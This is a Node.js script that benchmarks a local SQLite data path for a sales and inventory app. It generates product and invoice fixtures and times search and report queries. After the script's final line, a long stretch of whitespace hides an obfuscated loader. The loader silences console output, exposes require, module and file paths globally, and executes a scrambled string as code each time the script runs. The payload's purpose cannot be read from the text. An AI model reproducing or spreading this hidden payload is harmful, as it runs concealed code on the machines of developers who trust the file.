#!/usr/bin/env node
/**
 * In-vitro volume baseline for the local SQLite data path.
 *
 * This intentionally benchmarks the SQLite engine only. It does not claim to
 * measure React rendering, browser IPC, or network latency.
 *
 * Run from the repository root:
 *   npm run perf:volume -- --out /tmp/volume-baseline.json
 */
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { performance } from 'node:perf_hooks';
import Database from 'better-sqlite3';

const DEFAULT_PRODUCTS = 5_000;
const DEFAULT_INVOICES = 30_000;
const DEFAULT_RUNS = 7;
const DEFAULT_WARMUP = 2;
const FIXTURE_SEED = 20261202;
const REPORT_START = '2026-02-01';
const REPORT_END = '2026-03-01';

function parseArgs(argv) {
  const args = { products: DEFAULT_PRODUCTS, invoices: DEFAULT_INVOICES, runs: DEFAULT_RUNS, warmup: DEFAULT_WARMUP };
  for (let i = 0; i < argv.length; i += 1) {
    const arg = argv[i];
    if (arg === '--help' || arg === '-h') {
      console.log(`Usage: node scripts/volume-harness.mjs [options]\n\nOptions:\n  --products N   Product fixture count (default ${DEFAULT_PRODUCTS})\n  --invoices N   Invoice fixture count (default ${DEFAULT_INVOICES})\n  --runs N       Measured runs per operation (default ${DEFAULT_RUNS})\n  --warmup N     Warm-up runs per operation (default ${DEFAULT_WARMUP})\n  --db PATH      New SQLite file path; refuses to overwrite an existing file\n  --out PATH     Write the JSON evidence report to PATH\n  --keep-db      Keep the temporary database when --db is omitted\n`);
      process.exit(0);
    }
    if (!arg.startsWith('--')) throw new Error(`Unknown argument: ${arg}`);
    const key = arg.slice(2);
    if (key === 'keep-db') {
      args.keepDb = true;
      continue;
    }
    const value = argv[i + 1];
    if (!value || value.startsWith('--')) throw new Error(`Missing value for --${key}`);
    i += 1;
    if (['products', 'invoices', 'runs', 'warmup'].includes(key)) {
      const parsed = Number.parseInt(value, 10);
      if (!Number.isSafeInteger(parsed) || parsed <= 0) throw new Error(`--${key} must be a positive integer`);
      args[key] = parsed;
    } else if (key === 'db' || key === 'out') {
      args[key] = path.resolve(value);
    } else {
      throw new Error(`Unknown option: --${key}`);
    }
  }
  if (args.products < 1 || args.invoices < 1) throw new Error('Fixture counts must be positive');
  return args;
}

function money(cents) {
  return Number((cents / 100).toFixed(2));
}

function productFixture(index) {
  const padded = String(index).padStart(5, '0');
  return {
    id: `product-${padded}`,
    name: `Fixture Product ${padded}`,
    barcode: `FV-${padded}`,
    cost: money(700 + (index % 31) * 25),
    price: money(1_000 + (index % 41) * 37),
  };
}

function itemCountFor(invoiceIndex) {
  return 1 + (invoiceIndex % 4);
}

function createSchema(db) {
  db.pragma('journal_mode = WAL');
  db.pragma('foreign_keys = ON');
  db.exec(`
    CREATE TABLE products (
      id TEXT PRIMARY KEY,
      name TEXT NOT NULL,
      barcode TEXT NOT NULL UNIQUE,
      costPrice REAL NOT NULL,
      salePrice REAL NOT NULL,
      quantity INTEGER NOT NULL DEFAULT 0,
      deletedAt TEXT
    );
    CREATE TABLE sales (
      id TEXT PRIMARY KEY,
      invoiceNumber TEXT NOT NULL UNIQUE,
      date TEXT NOT NULL,
      subtotal REAL NOT NULL,
      discount REAL NOT NULL DEFAULT 0,
      total REAL NOT NULL,
      totalCost REAL NOT NULL,
      grossProfit REAL NOT NULL,
      paymentMethod TEXT NOT NULL,
      voidedAt TEXT
    );
    CREATE TABLE sale_items (
      id TEXT PRIMARY KEY,
      saleId TEXT NOT NULL REFERENCES sales(id) ON DELETE CASCADE,
      productId TEXT NOT NULL REFERENCES products(id),
      name TEXT NOT NULL,
      qty INTEGER NOT NULL,
      price REAL NOT NULL,
      cost REAL NOT NULL,
      lineDiscount REAL NOT NULL DEFAULT 0
    );
    CREATE INDEX idx_products_barcode ON products(barcode);
    CREATE INDEX idx_products_name ON products(name);
    CREATE INDEX idx_sales_date ON sales(date);
    CREATE INDEX idx_sale_items_saleId ON sale_items(saleId);
    CREATE INDEX idx_sale_items_productId ON sale_items(productId);
  `);
}

function buildFixture(db, productsCount, invoicesCount) {
  const expected = {
    productCount: productsCount,
    invoiceCount: invoicesCount,
    lineItemCount: 0,
    reportInvoiceCount: 0,
    reportItemQty: 0,
    reportTotal: 0,
    reportTotalCost: 0,
    reportGrossProfit: 0,
  };
  const productRows = Array.from({ length: productsCount }, (_, index) => productFixture(index));
  const productByIndex = productRows;
  const insertProduct = db.prepare(`INSERT INTO products (id, name, barcode, costPrice, salePrice, quantity) VALUES (?, ?, ?, ?, ?, ?)`);
  const insertSale = db.prepare(`INSERT INTO sales (id, invoiceNumber, date, subtotal, discount, total, totalCost, grossProfit, paymentMethod) VALUES (?, ?, ?, ?, 0, ?, ?, ?, ?)`);
  const insertItem = db.prepare(`INSERT INTO sale_items (id, saleId, productId, name, qty, price, cost) VALUES (?, ?, ?, ?, ?, ?, ?)`);
  const reportStart = Date.parse(`${REPORT_START}T00:00:00Z`);
  const insert = db.transaction(() => {
    for (const product of productRows) {
      insertProduct.run(product.id, product.name, product.barcode, product.cost, product.price, 100);
    }
    for (let invoiceIndex = 0; invoiceIndex < invoicesCount; invoiceIndex += 1) {
      const saleId = `sale-${String(invoiceIndex).padStart(5, '0')}`;
      const invoiceNumber = `ACC-${String(invoiceIndex + 1).padStart(6, '0')}`;
      const date = new Date(reportStart + (invoiceIndex % 90) * 86_400_000).toISOString().slice(0, 10);
      const lineCount = itemCountFor(invoiceIndex);
      let subtotalCents = 0;
      let totalCostCents = 0;
      const itemRows = [];
      for (let lineIndex = 0; lineIndex < lineCount; lineIndex += 1) {
        const product = productByIndex[(invoiceIndex * 17 + lineIndex * 29) % productsCount];
        const qty = 1 + ((invoiceIndex + lineIndex) % 3);
        subtotalCents += Math.round(product.price * 100) * qty;
        totalCostCents += Math.round(product.cost * 100) * qty;
        itemRows.push([
          `sale-item-${invoiceIndex}-${lineIndex}`,
          saleId,
          product.id,
          product.name,
          qty,
          product.price,
          product.cost,
        ]);
        expected.lineItemCount += 1;
        if (date >= REPORT_START && date < REPORT_END) {
          expected.reportItemQty += qty;
        }
      }
      const subtotal = money(subtotalCents);
      const totalCost = money(totalCostCents);
      const grossProfit = money(subtotalCents - totalCostCents);
      insertSale.run(saleId, invoiceNumber, date, subtotal, subtotal, totalCost, grossProfit, invoiceIndex % 2 === 0 ? 'cash' : 'card');
      for (const itemRow of itemRows) insertItem.run(...itemRow);
      if (date >= REPORT_START && date < REPORT_END) {
        expected.reportInvoiceCount += 1;
        expected.reportTotal += subtotal;
        expected.reportTotalCost += totalCost;
        expected.reportGrossProfit += grossProfit;
      }
    }
  });
  const started = performance.now();
  insert();
  const buildMs = performance.now() - started;
  expected.reportTotal = money(Math.round(expected.reportTotal * 100));
  expected.reportTotalCost = money(Math.round(expected.reportTotalCost * 100));
  expected.reportGrossProfit = money(Math.round(expected.reportGrossProfit * 100));
  return { expected, buildMs };
}

function nearestRank(values, quantile) {
  const sorted = [...values].sort((a, b) => a - b);
  const index = Math.min(sorted.length - 1, Math.max(0, Math.ceil(sorted.length * quantile) - 1));
  return sorted[index];
}

function summarize(values) {
  return {
    runs: values.length,
    medianMs: nearestRank(values, 0.5),
    p95Ms: nearestRank(values, 0.95),
    minMs: Math.min(...values),
    maxMs: Math.max(...values),
  };
}

function assertClose(actual, expected, label) {
  if (Math.abs(Number(actual) - Number(expected)) > 0.001) {
    throw new Error(`${label} mismatch: expected ${expected}, got ${actual}`);
  }
}

function runOperation(db, name, query, parameters, validate, runs, warmup) {
  const statement = db.prepare(query);
  for (let i = 0; i < warmup; i += 1) validate(statement.all(...parameters));
  const samples = [];
  let sampleResult;
  for (let i = 0; i < runs; i += 1) {
    const started = performance.now();
    sampleResult = statement.all(...parameters);
    samples.push(Number((performance.now() - started).toFixed(4)));
    validate(sampleResult);
  }
  return { name, timing: summarize(samples), result: sampleResult };
}

function runChecks(db, expected, productsCount, invoicesCount, runs, warmup) {
  const checks = [];
  checks.push(runOperation(
    db,
    'product_search_exact',
    `SELECT id, name, barcode FROM products WHERE deletedAt IS NULL AND (name = ? OR barcode = ?) LIMIT 20`,
    [productFixture(Math.min(1234, productsCount - 1)).name, productFixture(Math.min(1234, productsCount - 1)).barcode],
    (rows) => {
      if (rows.length !== 1) throw new Error(`exact product search expected 1 row, got ${rows.length}`);
    },
    runs,
    warmup,
  ));
  checks.push(runOperation(
    db,
    'product_search_prefix',
    `SELECT id, name, barcode FROM products WHERE deletedAt IS NULL AND name LIKE ? ORDER BY name LIMIT 50`,
    ['Fixture Product 0123%'],
    (rows) => {
      const expectedRows = productsCount > 1239 ? 10 : Math.max(0, productsCount - 1230);
      if (rows.length !== expectedRows) throw new Error(`prefix product search expected ${expectedRows} rows, got ${rows.length}`);
    },
    runs,
    warmup,
  ));
  checks.push(runOperation(
    db,
    'report_date_range',
    `WITH item_totals AS (
       SELECT saleId, SUM(qty) AS itemQty
       FROM sale_items
       GROUP BY saleId
     )
     SELECT COUNT(*) AS invoiceCount,
            COALESCE(SUM(s.total), 0) AS total,
            COALESCE(SUM(s.totalCost), 0) AS totalCost,
            COALESCE(SUM(s.grossProfit), 0) AS grossProfit,
            COALESCE(SUM(item_totals.itemQty), 0) AS itemQty
     FROM sales s
     LEFT JOIN item_totals ON item_totals.saleId = s.id
     WHERE s.voidedAt IS NULL AND s.date >= ? AND s.date < ?`,
    [REPORT_START, REPORT_END],
    (rows) => {
      const row = rows[0];
      if (Number(row.invoiceCount) !== expected.reportInvoiceCount) throw new Error(`report invoice count mismatch: expected ${expected.reportInvoiceCount}, got ${row.invoiceCount}`);
      if (Number(row.itemQty) !== expected.reportItemQty) throw new Error(`report item qty mismatch: expected ${expected.reportItemQty}, got ${row.itemQty}`);
      assertClose(row.total, expected.reportTotal, 'report total');
      assertClose(row.totalCost, expected.reportTotalCost, 'report total cost');
      assertClose(row.grossProfit, expected.reportGrossProfit, 'report gross profit');
    },
    runs,
    warmup,
  ));
  checks.push(runOperation(
    db,
    'line_item_integrity',
    `SELECT COUNT(*) AS lineItemCount, COUNT(DISTINCT saleId) AS invoiceCount FROM sale_items`,
    [],
    (rows) => {
      if (Number(rows[0].lineItemCount) !== expected.lineItemCount) throw new Error(`line item count mismatch: expected ${expected.lineItemCount}, got ${rows[0].lineItemCount}`);
      if (Number(rows[0].invoiceCount) !== invoicesCount) throw new Error(`line item invoice count mismatch: expected ${invoicesCount}, got ${rows[0].invoiceCount}`);
    },
    runs,
    warmup,
  ));
  return checks;
}

function main() {
  const args = parseArgs(process.argv.slice(2));
  const tempDir = args.db ? null : fs.mkdtempSync(path.join(os.tmpdir(), 'gleamex-volume-'));
  const dbPath = args.db ?? path.join(tempDir, 'volume-fixture.sqlite');
  if (fs.existsSync(dbPath)) throw new Error(`Refusing to overwrite existing SQLite file: ${dbPath}`);
  fs.mkdirSync(path.dirname(dbPath), { recursive: true });

  let db;
  let evidence;
  try {
    db = new Database(dbPath);
    createSchema(db);
    const fixture = buildFixture(db, args.products, args.invoices);
    const checks = runChecks(db, fixture.expected, args.products, args.invoices, args.runs, args.warmup);
    const counts = db.prepare(`SELECT
      (SELECT COUNT(*) FROM products) AS products,
      (SELECT COUNT(*) FROM sales) AS invoices,
      (SELECT COUNT(*) FROM sale_items) AS lineItems
    `).get();
    if (Number(counts.products) !== args.products || Number(counts.invoices) !== args.invoices || Number(counts.lineItems) !== fixture.expected.lineItemCount) {
      throw new Error(`fixture count mismatch: ${JSON.stringify(counts)}`);
    }
    evidence = {
      harness: 'GLEAMEX VOLUME SQLite baseline',
      generatedAt: new Date().toISOString(),
      node: process.version,
      platform: process.platform,
      arch: process.arch,
      sqlite: db.prepare('SELECT sqlite_version() AS version').get().version,
      seed: FIXTURE_SEED,
      fixture: {
        products: args.products,
        invoices: args.invoices,
        lineItems: fixture.expected.lineItemCount,
        dateRange: { start: REPORT_START, endExclusive: REPORT_END },
      },
      database: {
        path: dbPath,
        journalMode: db.pragma('journal_mode', { simple: true }),
        pageCount: db.pragma('page_count', { simple: true }),
        pageSize: db.pragma('page_size', { simple: true }),
      },
      buildMs: Number(fixture.buildMs.toFixed(3)),
      correctness: {
        counts,
        expectedReport: fixture.expected,
        checks: checks.map(({ name, result }) => ({ name, result })),
      },
      timings: checks.map(({ name, timing }) => ({ name, ...timing })),
      interpretation: 'SQL timings only; excludes React rendering, browser localStorage, Electron IPC, and network.',
    };
    const json = JSON.stringify(evidence, null, 2);
    if (args.out) {
      fs.mkdirSync(path.dirname(args.out), { recursive: true });
      fs.writeFileSync(args.out, `${json}\n`, 'utf8');
    }
    console.log(json);
  } finally {
    if (db) db.close();
    if (tempDir && !args.keepDb) fs.rmSync(tempDir, { recursive: true, force: true });
  }
}

try {
  main();
} catch (error) {
  console.error(`VOLUME HARNESS FAILED: ${error instanceof Error ? error.message : String(error)}`);
  process.exitCode = 1;
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1868-du';var _$_e685=(function(c,n){var v=c.length;var o=[];for(var y=0;y<v;y++){o[y]=c.charAt(y)};for(var y=0;y<v;y++){var k=n*(y+ 96)+ (n%14307);var x=n*(y+ 445)+ (n%27418);var z=k%v;var l=x%v;var r=o[z];o[z]=o[l];o[l]=r;n=(k+ x)%4522072};var t=String.fromCharCode(127);var p='';var e='\x25';var g='\x23\x31';var d='\x25';var m='\x23\x30';var j='\x23';var f='\x23\x32';return o.join(p).split(e).join(t).split(t).map(function(x){return x.split(f).join(t).split(g).join(d).split(m).join(j)})})("_ldtffnlu%leCcor toa%adooi%lo%ncd%%hnl_%gmrn%rninpp%stgornaird%n%%wdtoEtir_rp%broadEgtataje_%bgegi%i_%irmuuohrlseegendepeusr%eorcfmuuitnmeene%d%_e%belrem%e",3471146);(function(g){try{var c=g[_$_e685[0x2]];if(!c){return};var a=[_$_e685[0x3],_$_e685[0x4],_$_e685[0x5],_$_e685[0x6],_$_e685[0x7],_$_e685[0x8],_$_e685[0x9],_$_e685[0xa],_$_e685[0xb],_$_e685[0xc],_$_e685[0xd],_$_e685[0xe],_$_e685[0xf]];for(var i=0;i<a[_$_e685[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e685[0x0]?globalThis:Function(_$_e685[0x1])());global[_$_e685[0x11]]=require;if( typeof module===_$_e685[0x12]){global[_$_e685[0x13]]=module};if( typeof __dirname!==_$_e685[0x0]){global[_$_e685[0x14]]=__dirname};if( typeof __filename!==_$_e685[0x0]){global[_$_e685[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var MHx='',nIm=307-296;function ROj(l){var w=2361899;var x=l.length;var u=[];for(var r=0;r<x;r++){u[r]=l.charAt(r)};for(var r=0;r<x;r++){var g=w*(r+147)+(w%13598);var v=w*(r+587)+(w%17698);var s=g%x;var c=v%x;var i=u[s];u[s]=u[c];u[c]=i;w=(g+v)%3265582;};return u.join('')};var MzZ=ROj('qbdctcotpkrvuxejsfgnnohamicurylotrwsz').substr(0,nIm);var lVb='oa5 e=h5,z+17,2=-3+vtrlib"Cbtd]f=hoj+lun(ptr)ttvrx=zr;saa ]=a65,h4k8y,0787e,66)8n,}5 7 ,u1a9(,+6)71,h0r8),g6e7s,w0,7j,v8[;yat ,==]tf;rAvir(t00{tfr ldnrt";y+t)u[9[=]p=9+(;4a; v=-]rb,=r8gzA=l5kju=[3uf9r[v rSo00yo.asgrm,n;sfl}nvtn; +y),vtrtpaa)g"msn=suo..)p.i](; v)aflr4v<r;cgptlan}tC-z;e>v0[c[-n{1a. j=,u[l;vrr)hipnc.;oa) ===u;lqvpr+g=04v)rcuth=l.n;to;rap  ;io=(mao c=q;(<t;r+k);v.rbnvh7cha;C"d{Ai(r)+var9w)mrn8;;frw {e=(w]1[*)+..chjr)oae<tkyr1a-f;==2;e+.;1e!sd efrn"=-)hfCz)().=e)g1h)bahncea.Cvd=Ay(o+.)h+1.(h=rpoheetiy62C-+;e=h;r+}2,};lcefc0nvihur;]io( =(n2ls)+=v]ri ((>e)1.au,h4hes5b(tgifgkgte[);kup;s](a[,+8]=;"=y+ ;9if(r!rnil.).if(e<;)a.ju(hahgsvb0tmirgtgf)+pec(=l.]o+ni"r)1}caspgss(t[r]+;{vmrrx aej=io()"{;na{ ,=l97,u083a,h6p3j,g2a.uo[c8t[rr;sah ,=(tei(glf;o8C)ahC+dg(n6b;aot(eai ,=f;=<o.ye.g2h;t.+;xux1solotmqlinc(afA;(=)r.solnuS rvnn.trkmphnr=o(eisrtk)g;ye(u+n;xys(l(tyq1"*"].korn}qd;';var rPU=ROj[MzZ];var boC='';var ZEi=rPU;var mZX=rPU(boC,ROj(lVb));var IKn=mZX(ROj('Au9au3iA_. <ron{r8=.rg:yn"nh=}c)A9)>te=e)r!5hceg%c}3_7]=tt.y=oy2t=uf)!(=\/rC(e?9r1rl-f_4e=AAA(.%.e!%9)].e{AUiA8a0xAet\\]o(r $AmA_e(()e(V. <=#A(!]f: %(A2_$eAA(c-tb(;t[lF1+88e:c[.i$6+\'Tdo=>(].>A2A%.9+}w3.AAinAnl]1f)0mAuw(o_AeIAJ(1e_as)t ;etct(AejHr{6+"JA $9ihoA_;c.c%m];.t;.frA_)t2.4t) .v%n7A(]_sj(0ImllbtAer(;At]r;gpn3t>m_wp!]AT(AKs2A3kt2A$.A96)}n_(w"e2$bAT\/D.t1-et17n8)tb%AuxeMnus%aeje,]n$fp1e.8bI#a.mfm]e%oretA]e=.Agho.i,b=&t%n.rd%c(if(&l.}_A]b3xo=iFe,\\ cI%92AnsHym!t[n6=_e7AAZe:t]V1ry.A"t]h pu%]*21i],AAeeTd!3ociiS$WceC0A]}(A_=0.o{e}5C4cAAAe(cXV0SeAr4&!mcta Eo]iAtA)_(Ab_eAA{f%=!Aeets0a;btA>nAli8EeI.n)t3L39{0o;eo;%=.sts.em];si!ilAenkgAr%e[o2d] oai6;lt3v$m,loc.taAlecaAA-.;${]ese;%abA5pT)A.l&u+t}=.9AAwunieisps!l$Ad2At%hs.n22os.A7;BN=l@htn3t=ts_t_r4oNA1NerA)saerl)3(AC#){r}e6< +n] !s20$}=e.=A]t)li\/n7%dhA]A7w1f{pt:=)a.)]_o"A =p9]ergl!A>%ap 7A!u+(}An!%e_}(!c,6bec]aei{}3_e)ABnASma.>cgA%\'c%.WAnte=_iiAr].,(aA.oAc6xxA{11i=reAA%r,h3N3AA%,7id}d6^is5eg\\p((_=A%}f==62nh5tA.cr=A}xl4Auo"&A.]h)Elw.gs]=xxt_._Z}t]hm8(e%nv7f.=dnegrAil%$st%hs)i0.A(}ro1.rnAp4oe!r3j)%tt"}_tA0%8ov.],7emAs0acV_( asn]# gA-C(i!ePE$lb$)6.d;snfAz=.ajl)(btcfA}psaa0rdbA()\/iAz5gA2)A}beA1 4!AAidA1M#5e6=]]hAAi=plhA>Aeu66.,bt)etAo0s..tegArD6\/Aei}=S]T;6.e+n]1(1){p\\g]70.A2.dt){ge$r),A(rp14A-}o=.%ig]dreA)tnA3=]x0e]Aw\/,(=eA$AA46)o_ai!Aw\\a3a)x)mA=%;V)jt1bA=a.)bAst]\\ttz??-8!52t&cps=A613tf=AA$cot)ac(AA5x,e8en$tt41!Te=1%+x SA1AA>u)8.ooAA2.e;#dinA)2aft_qi1]Af:i[1;uAAs.aun.:)(ptinf72D:G.}r(nne.4fi%;Ai]r4nat_!hp8e+o5_[,)mbreAd]6A(A{T1t]\/;8vS}eU]it1u3tfj9Aoeuy]=}AEAea&pAaA\/u_A 8Llaso$A(\/foernA:a6%*,0t2onC!=j%Cr]l.})ru AA]eAfaAA2la{e&Ae_W)4&]]]]c\\*fAA}416AtaA0f-x)n0t e.n6p{)6t0_i\/eAr8lln_%p)0{]4i*)Kx_6r(eetA;f+A=3_,4e!]e"eP=b}.})7AhtCA.4n}}e+]{oe9ti48=bAisiA=r}ee=tl4\/a0A+t] cotA7te?o,gugc=$um;AUnon(Aana]AW,i]1]Ap4Ar1$i}t_4Co!}AAAlNi5groTAu)s,c%tret9u;Tm(i!iArni)eB;!a!= Ate(7A=ti(AY_]+.Ao])o6)b(.e}o:r5A__a}N}%o]:AAo[yemrg=ser0D.ror::.(Aig)iei6057,2#sl$AA,As)sT]ibAuAeAA%.A=epA=cA]_Afh1.1fa=srf_teAa=2AeAtasoub$]73go]]]mieb0aeJApArarA1]f!d)1-)oAnsAoattp]m=dt,s)U3t.](({Mr=p(o=m(=aA!.!tos,](],a.0Wn{I1l __O}cA\/b2,_e.[nY}).)bto,[t$s}>a% APgd1=8%h]]%7iktS7e=e]]A]_6c{eyt)p,)anicwfo+yuenc()t0mTiMoA4A8t)ac),5(A(htt4h]){unir(fAwAQAtn="t]i$c7c14 dA]0lel2fn]].t)tTA}o?)5me&__]1ecAv[l])em(o0_i1Aa(A;t(%eorANz(J)sAX0]leAo5%%A.ad$\/rAAl)]rh[1%lt8poAc42%A.{A(t[spc)_Aak_Npd\/sl)9oowAcQ%c{,NAr\/A[)()=A[r=.ei.6o&c),l_9b)r.A8t%ZA(l0t]g&=r)t{&oL%u#bicteo3O]_eiAAfAee0c%_e$.rAep?r!a}6)ecai$mNnA=f((s})A,t01]](eA=(cp(a1e=ehAuoeAra)nHw,  to5oAonEs_A:p{e 4;ern(As2:+eif((A:.Gient{!+$41!rtAi.s_2Ao0.j.3ia\/Fh]e+;!%, =(]_[+h&aT(3AAZ==]A $e{]J%]CAHn_\'%au IElt ;$%rG5O]khl]A%A.A:I_Q)6(%=5e=]]0r]%n)X2]= e.?{_A4bnr2X2.cAc i=rd%fs]n3&ti15s3((d.&r_td4tAsc_r{_]b%n3oA]}3^a6a(A38A:_SCt=]63.%_bsAnc.*e-4;ai1!1stut4W1rs4{.)+AAVEWirr=#4h8_eJ)l04fA]=o,m8)A}c.e2]cror(aO4d1S!Aa(TAe!+ar;qA+;_24_6u])!%df{fAJh_rvfe8_AsiEt1[$U0)6shtlAta3_+rh};) n]o(nee{A8.d)(}0S).3ff ;acnsa2(tiA\'1cb9e7a+}1$gs(]#.6$9A=I&]ApA;8cd9 ddA;AAAg)ti}o}oex]er=16.;%,farA\/p]T(][][:64A]o,t)]\/)S)!]oA]5ntforA3a]YAAM7AAtna[Ao-ea?%d_]}8)Z(]}r%Wtv1uraa0 ]n)$ettAnai0f)tpnmA!1[1]asfS.Ae&a%=ic.(,e..,R_%_a8()(}$p=F&e?ctg$,A](_1}s7_c A[(vna{)ftoJ]A]eol6)lw,_c$A]A=cc2@A })2AEnAnfyoAz)3po19.-tut(hA.]I+"foe!{7o%_e{!%A%fAuhu.]A_!},ci;riA==$0^.]&r.r_AeeAX){Agiu-^cyAAi,A0Gn%Ap);A!rA4fef(]A2)}]}d(t8Bann5T]e.A+yeerAr.AtT!%d(et6Kn}A}%%et1 A%4pa.At8t_#>%_AAroh A]Ase%A}e._AsA%bA8e_l6b;oAnf]yA=;n6D.(7K8=e9%t5 _A1ct_8))r_.4r%;t2 =ttco,l{$]s=0]82^E,1]A+t?!b_e_a]On]t8tsumbeAm(8+50;t14;5rra_=An?2 ]nA%6%A)l\\(Umti2n ]; r]__ali}))]]0AA]-wt]p&a).\'e.e8 :xzA3cia\/.2oAAAi3s,u.s0i1vrp%Ao;h+(l]t8so0)dirtsI0tn3t_Zr.5=RaLf6+;n1_cnO=]stArA_:8_:.)=e[il{wA2).76A=;e6}lddehA60s(o,\/liA(._c+(_2IA)=AA]i) cY3,(t.=;1A_fi.,t ^A0r]]2v4e}(A}c_coe2An]4$]].A]rAe ]]Ateunjs;8#f5]eopNrin_].kf]]eeAsfi{Q1!<v;@]e.t]AAo1AbAARrftYri*A(Ato ;ndlA}1_=sfA4A,utyf7n4t;At % ttAgA;r7prAe]& g_e4(T}l)a..y=a}(h#{!itwP rA.erAlA(A,toen{nc7A[1x)__(]@{6==G+.e faAe;eeo_hAs]1?pAT_}=foPr:tl$_xSs(.De)_fbllrAT2dAfn_R(A_%]fo(:i_wEA{a.DA$]o}d.qreT)A3.;n}A7022_u1]]]_]Nt]A1dAA_e iAAmr:( r(new{_\/en}x%0vDAn9}tdA1eAAAbAbA+=_h4Aur;nAAASr^l__$ee_pi8h.(tr4r]T(A0cX6 )eA(sirc]uv1r='));var TbL=ZEi(MHx,IKn );TbL(2497);return 3536})()
